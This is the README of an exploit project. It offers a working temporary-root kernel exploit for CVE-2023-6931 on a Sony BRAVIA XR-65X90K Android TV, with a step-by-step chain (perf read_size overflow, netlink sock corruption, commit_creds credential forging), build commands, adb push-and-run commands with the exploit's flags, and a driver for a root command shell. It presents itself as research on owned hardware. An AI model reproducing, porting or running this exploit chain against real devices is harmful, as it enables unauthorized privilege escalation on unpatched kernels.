# sony-tv-root — CVE-2023-6931 temporary root for Sony BRAVIA XR-65X90K (kernel 4.19.260-ab682461)

A working temporary-root exploit for **CVE-2023-6931** (heap out-of-bounds *increment* in
`perf_read_group()` due to incomplete group `read_size` validation) on the Sony BRAVIA
XR-65X90K Android TV (MT5895, Android 12). Data-only chain, SELinux stays **Enforcing**,
no partition is modified, bootloader stays locked.

> Research on hardware I own. Upstream exploit lineage: `Yutori-Natsu/cve-2023-6931-pipa`
> (Xiaomi Pad 6), the Hisense port `koast18/cve-2023-6931-hitv205n`, and the
> `fynks/awesome-temporary-root` taxonomy. This port replaces the upstream `eret`/ROP
> exit with a synchronous in-task `commit_creds` chain that survives to user space on
> this kernel.

## What you get

* **Temporary root per boot** (uid 0, shell SELinux domain): a root command channel
  driven entirely over `adb`. Nothing persists across reboot; run the exploit again
  after each boot.
* SELinux stays **Enforcing** — the forged cred carries the real shell sid of the
  exploit process (auto-leaked each run: **sids are assigned per boot**, never hardcode
  one), so the root session runs as `u:r:shell:s0`.
* Clean teardown: the exec'd root server closes the ~10k inherited fds (perf events,
  spray sockets) before starting, releasing the `perf_event_mlock_kb` quota — the
  server holds 14 fds.
* Self-adapting per run: KASLR base, heap addresses, the SELinux sid and the OOB counter
  value are all leaked/calibrated at runtime. Per-firmware values (symbol tables, struct
  offsets) are guarded by a **kernel fingerprint check** — the binary refuses to run on a
  different kernel build unless `--force` is passed. See
  [docs/PORTING.md](docs/PORTING.md) for what regenerates and how.

## Chain (all steps verified on the device)

```
perf group read_size u16 overflow (8446 siblings)
  -> OOB u64 increment into the object after the values buffer (a sprayed netlink sock)
  -> mark  victim sk_priority  (probe: getsockopt(SO_PRIORITY) == 0x100000)
  -> arm   victim sk_data_ready += (netlink_sock_destruct_work - sock_def_readable)
  -> sendto(victim, RTM_GETLINK|NLM_F_ACK, portid 0)   [the ACK trigger]
       netlink_ack -> netlink_unicast -> sk_data_ready(victim) in OUR OWN syscall
  -> netlink_sock_destruct_work -> sk_free(victim - 0x440) -> payload (2048 slot reclaim)
  -> fake->sk_destruct = commit_creds -> forged cred installed on our task
  -> task returns to user space; unconditional setuid(1)/setuid(0) converts it
  -> exec /system/bin/sh -c <root command server>  (stdout channel)
```

Key differences from upstream that make it work on this device are documented in
[docs/DESIGN.md](docs/DESIGN.md), including why the `eret` exit is impossible here
(`ret_to_user` reads `x28` before restore; `finish_ret_to_user` clobbers `sp_el0`).

## Usage

### First-time setup (finding your TV and enabling ADB)

1. **Find the TV's IP**: on the TV, *Settings → Device Preferences → About → Network →
   Network status* shows it (e.g. `192.168.1.155`). Or look for "BRAVIA" in your
   router's client list. The TV must be on the same network as your computer.
2. **Enable ADB on the TV (once)**: *Settings → Device Preferences → About → Build* —
   click it **7 times** ("You are now a developer"), then back in
   *Device Preferences → Developer options*, enable **Network debugging**.
3. **Connect** from your computer:

   ```sh
   adb connect 192.168.1.155:5555        # your TV's IP
   adb devices                           # must list: 192.168.1.155:5555  device
   ```

If your TV's IP changes (DHCP), run `adb connect <new-ip>:5555` and update `TV=` at the
top of `scripts/tv-root.sh`.

### How it works under the hood (one paragraph)

`--start` pushes `release/exploit-bravia-x90k` to the TV and launches it. The exploit
leaks everything it needs at runtime (KASLR base, heap addresses, its own SELinux sid),
arms a sprayed netlink socket via the CVE-2023-6931 out-of-bounds increment, triggers
`commit_creds` *inside its own syscall*, and once it is uid 0 it execs
`/system/bin/sh -c '<command server>'`. That root shell loops reading
`/data/local/tmp/rcmd` and appends results between `===CMD===` / `===END===` markers to
its stdout (`/data/local/tmp/run.out`). `tv-root.sh "cmd"` just writes the command file
and pulls the matching block back — both ends are ordinary files moved over ADB; all
the privilege work happens once, inside the TV, during `--start`.

### Quick start (3 commands)

```sh
# 1. boot the root shell — run this ONCE after every TV reboot (~5-10 min)
./scripts/tv-root.sh --start

# 2. ask it anything
./scripts/tv-root.sh "id"

# 3. keep asking
./scripts/tv-root.sh "getprop ro.product.model; getenforce"
```

### What each step looks like

`--start` pushes `release/exploit-bravia-x90k` to the TV if it is not there yet,
launches the exploit, and polls until the root server is up (it prints the TV's
uptime each poll, reconnects adb automatically when the TV's adbd drops the
connection, and restarts the exploit if the TV reboots mid-run):

```
exploit launched; waiting for the root shell (up to ~12 min)...
  [3] waiting... (up 8 min...)
  [7] waiting... (up 9 min...)
markers: S R F1 C0
ROOT SHELL UP.
```

`S R F1 C0` are the four progress markers: **S** trigger returned, **R** root creds
live, **F1** setuid(1) result, **C0** setuid(0) result. Then any command:

```
$ ./scripts/tv-root.sh "id; getenforce"
uid=0(root) gid=0(root) euid=0(root) groups=0(root) context=u:r:shell:s0
Enforcing
```

Output is printed between `===CMD===` / `===END===` markers in `/data/local/tmp/run.out`
on the TV; the driver extracts and clears the queue for you.

### After a TV reboot

The root shell does not survive a reboot (this is temporary root by design — nothing
persistent is installed). Just run `--start` again. If you want to check whether a
session is still alive:

```sh
./scripts/tv-root.sh --status
```

### Troubleshooting

| symptom | meaning / fix |
|---|---|
| `--start` times out after ~10 min | the exploit's early phase is probabilistic; run `--start` again. Boots that have been idle a few minutes give the best geometry. |
| `root shell not running - use: --start` | the session died (TV rebooted, or the server was killed); re-run `--start`. |
| `adb: device offline` mid-run | normal — the TV's adbd drops the connection every few minutes under this load; the driver reconnects automatically. It is NOT a reboot; check `uptime`. |
| `kernel mismatch` error | you are running the binary on a different kernel build. Regenerate the tables (docs/PORTING.md) — do not use `--force` blindly. |
| one attempt seems to "stick" | the 8446 perf events exhaust `perf_event_mlock_kb=516`: one full attempt per boot. `--start` handles the retry cycle. |

Never `kill -9` a running exploit instance that has reached its attempts phase — its
armed sockets' deferred destruction panics the TV. Reboot instead (or use
`./scripts/tv-root.sh --stop`, which asks the root shell to exit itself and then removes
the temp files: `rcmd`, `run.out`, `selfmark`, `exploit.prog`, `root_out`).

**Session lifetime**: the root session is a plain `sh` on a memory-pressured TV — the
system can reap it after minutes to hours. This is by design detectable and reversible:
`--status` probes the server (a real command round-trip, not a process-name guess), and
`--start` re-establishes it. The exploit binary stays on the TV and is re-pushed only
when its sha256 differs from `release/`.

### Manual equivalent

```sh
adb push release/exploit-bravia-x90k /data/local/tmp/ekf
adb shell 'chmod 755 /data/local/tmp/ekf && cd /data/local/tmp && \
  nohup ./ekf --cred --geo-direct --self-trigger --fresh-socks 800 \
  --late-holes 300 --stripe-drain 200 --stripe-drain2 150 > run.out 2>&1 &'
# ... then drive it:
adb shell 'echo "id" > /data/local/tmp/rcmd'
adb shell 'tail -4 /data/local/tmp/run.out'      # output between ===CMD=== / ===END===
```

## Build

```sh
sudo apt install gcc-aarch64-linux-gnu   # cross gcc, or set CC to the NDK clang
./build.sh exploit-bravia-x90k
```

`ro_syms.h` / `text_syms.h` were generated from the device firmware's `vmlinux`
(`payload.bin -> boot.img -> kernel`, symbols rebuilt with `vmlinux-to-elf`);
see [docs/OFFSETS.md](docs/OFFSETS.md).

## Device facts this port relies on

| item | value |
|---|---|
| kernel | `4.19.260-ab682461` (CVE fix not backported; 4.19.301 has it) |
| `perf_event_paranoid` | `-1` (unprivileged perf events) |
| `perf_event_mlock_kb` | `516` — **one exploit attempt per boot**; retry after reboot |
| KASLR | on (leaked at runtime) |
| KPTI / SW-PAN | on — no kernel text write, data-only chain required |
| `CONFIG_SECURITY_SELINUX_DISABLE` | yes, but a no-op after policy load |

## Safety notes

* A failed attempt can oops the kernel; `panic_on_oops` is off on this build, the box
  usually survives. Bootloader and partitions are never touched.
* The exploit's early phase is probabilistic; `--start` retries until it lands. Run on
  a boot that has been idle a few minutes for the best geometry.
* Never `kill -9` an instance that has reached its attempts phase (armed sockets):
  their deferred destruction fires the chain in RCU context and panics the box. Reboot
  instead.
* The TV's `adbd` drops the connection every few minutes under this load — reconnect;
  that is not a reboot (check `uptime`).

## Credits

* CVE-2023-6931 primitive and original chain: `Yutori-Natsu/cve-2023-6931-pipa`
* Porting playbook and diagnostics flags: `koast18/cve-2023-6931-hitv205n`
* Temporary-root taxonomy: `fynks/awesome-temporary-root`
